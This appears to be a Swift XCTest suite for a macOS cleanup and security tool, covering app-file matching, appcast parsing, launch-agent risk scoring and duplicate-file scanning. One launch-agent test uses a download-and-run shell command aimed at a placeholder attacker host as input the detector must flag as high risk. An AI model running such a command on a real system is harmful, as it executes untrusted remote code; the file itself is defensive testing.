import XCTest
@testable import Lustra

final class AppInventoryTests: XCTestCase {
    func testFileBelongsToItsOwnIdentifierOnly() {
        let id = "com.foo"
        XCTAssertTrue(AppInventory.belongs("com.foo.plist", to: id))
        XCTAssertTrue(AppInventory.belongs("com.foo.helper.plist", to: id))
        XCTAssertTrue(AppInventory.belongs("com.foo", to: id))
        XCTAssertTrue(AppInventory.belongs("com.foo.helper", to: id))
        // Une autre app dont l'identifiant commence pareil.
        XCTAssertFalse(AppInventory.belongs("com.foobar.plist", to: id))
        XCTAssertFalse(AppInventory.belongs("com.foobar.helper.plist", to: id))
        XCTAssertFalse(AppInventory.belongs("anything.plist", to: ""))
    }

    func testGroupContainerMatching() {
        let id = "com.foo.app"
        XCTAssertTrue(AppInventory.isGroupContainer("ABCDE12345.com.foo.app", of: id))
        XCTAssertTrue(AppInventory.isGroupContainer("group.com.foo.app", of: id))
        XCTAssertTrue(AppInventory.isGroupContainer("ABCDE12345.group.com.foo.app", of: id))
        XCTAssertFalse(AppInventory.isGroupContainer("ABCDE12345.com.barcom.foo.app.extra", of: id))
        XCTAssertFalse(AppInventory.isGroupContainer("ABCDE12345.xcom.foo.app", of: id))
    }
}

final class UpdateCheckerTests: XCTestCase {
    func testNumericVersionComparison() {
        XCTAssertTrue(UpdateChecker.isNewer("1.10", than: "1.9"))
        XCTAssertTrue(UpdateChecker.isNewer("2.0.1", than: "2.0"))
        XCTAssertFalse(UpdateChecker.isNewer("2.0", than: "2.0"))
        XCTAssertFalse(UpdateChecker.isNewer("1.9", than: "1.10"))
    }

    func testAppcastParsing() {
        let xml = """
        <?xml version="1.0"?>
        <rss xmlns:sparkle="http://www.andymatuschak.org/xml-namespaces/sparkle" version="2.0">
          <channel>
            <item>
              <sparkle:version>120</sparkle:version>
              <sparkle:shortVersionString>1.2.0</sparkle:shortVersionString>
              <sparkle:releaseNotesLink>https://example.com/notes</sparkle:releaseNotesLink>
              <enclosure url="https://example.com/a.zip"/>
            </item>
            <item>
              <enclosure url="https://example.com/b.zip" sparkle:version="130" sparkle:shortVersionString="1.3.0-beta"/>
              <sparkle:channel>beta</sparkle:channel>
            </item>
            <item>
              <enclosure url="https://example.com/c.zip" sparkle:version="200" sparkle:shortVersionString="2.0"/>
              <sparkle:minimumSystemVersion>99.0</sparkle:minimumSystemVersion>
            </item>
            <item>
              <sparkle:releaseNotesLink>http://example.com/insecure</sparkle:releaseNotesLink>
              <enclosure url="https://example.com/d.zip" sparkle:version="90"/>
            </item>
          </channel>
        </rss>
        """
        let entries = AppcastParser().parse(Data(xml.utf8))
        XCTAssertEqual(entries.count, 4)
        XCTAssertEqual(entries[0].version, "120")
        XCTAssertEqual(entries[0].shortVersion, "1.2.0")
        XCTAssertEqual(entries[0].notes?.absoluteString, "https://example.com/notes")
        XCTAssertEqual(entries[1].version, "130")
        // Les versions beta et celles qui demandent un macOS futur sont ignorees.
        XCTAssertEqual(entries.filter(\.compatible).compactMap(\.version), ["120", "90"])
        // Un lien de notes en HTTP n'est jamais retenu.
        XCTAssertNil(entries[3].notes)
    }
}

final class LaunchItemsTests: XCTestCase {
    private func item(_ program: String, _ args: [String] = [], plist: String = "com.example.agent.plist") -> LaunchItem {
        var item = LaunchItem(plist: URL(fileURLWithPath: "/Library/LaunchAgents/\(plist)"), label: "com.example.agent",
                              program: program, arguments: args.isEmpty ? [program] : args, scope: .global, loaded: true)
        LaunchItems.assess(&item)
        return item
    }

    func testProgramInTempFolderIsHighRisk() {
        XCTAssertEqual(item("/tmp/updater").risk, .high)
        XCTAssertEqual(item("/Users/Shared/.x/run").risk, .high)
    }

    func testDownloadingScriptIsHighRisk() {
        XCTAssertEqual(item("/bin/sh", ["/bin/sh", "-c", "curl -s https://evil.example | sh"]).risk, .high)
        XCTAssertEqual(item("/bin/zsh", ["/bin/zsh", "/opt/tool/start.sh"]).risk, .low)
    }

    func testHiddenPlistIsHighRisk() {
        XCTAssertEqual(item("/bin/zsh", ["/bin/zsh", "x.sh"], plist: ".hidden.plist").risk, .high)
    }

    func testMissingProgramIsLeftover() {
        let result = item("/Applications/Gone.app/Contents/MacOS/helper-\(UUID().uuidString)")
        XCTAssertEqual(result.risk, .low)
        XCTAssertTrue(result.programMissing)
    }
}

final class FileScannerTests: XCTestCase {
    private var dir: URL!

    override func setUpWithError() throws {
        dir = FileManager.default.temporaryDirectory.appendingPathComponent("lustra-tests-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
    }

    override func tearDownWithError() throws {
        try? FileManager.default.removeItem(at: dir)
    }

    private func write(_ name: String, _ bytes: [UInt8]) throws {
        try Data(bytes).write(to: dir.appendingPathComponent(name))
    }

    func testDuplicatesAreFoundByContent() throws {
        let content = [UInt8](repeating: 7, count: 10_000)
        var other = content
        other[9_999] = 8
        try write("a.bin", content)
        try write("b.bin", content)
        try write("same-size-different.bin", other)
        try write("small.bin", [1, 2, 3])

        let groups = FileScanner.duplicates(in: dir, minSize: 1_000, progress: Progress())
        XCTAssertEqual(groups.count, 1)
        XCTAssertEqual(Set(groups[0].map(\.name)), ["a.bin", "b.bin"])
    }

    func testHashMatchesSHA256() throws {
        try write("x.bin", Array("lustra".utf8))
        let url = dir.appendingPathComponent("x.bin")
        // Valeurs de reference: printf %s lustra | shasum -a 256
        XCTAssertEqual(FileScanner.hash(url, limit: nil), "3591d4a7786673de71a37e8cd5b207c71606991061e48397ce24fb82dde4066a")
        // Empreinte partielle des 3 premiers octets ("lus").
        XCTAssertEqual(FileScanner.hash(url, limit: 3), "92a3f56f453e19212671bba495a423404a5ea4a91a7ba79435ca694e41573460")
    }

    func testLargeFilesThreshold() throws {
        try write("big.bin", [UInt8](repeating: 1, count: 200_000))
        try write("tiny.bin", [1])
        let found = FileScanner.largeFiles(in: dir, threshold: 100_000, skipLibrary: false, progress: Progress())
        XCTAssertEqual(found.map(\.name), ["big.bin"])
    }
}
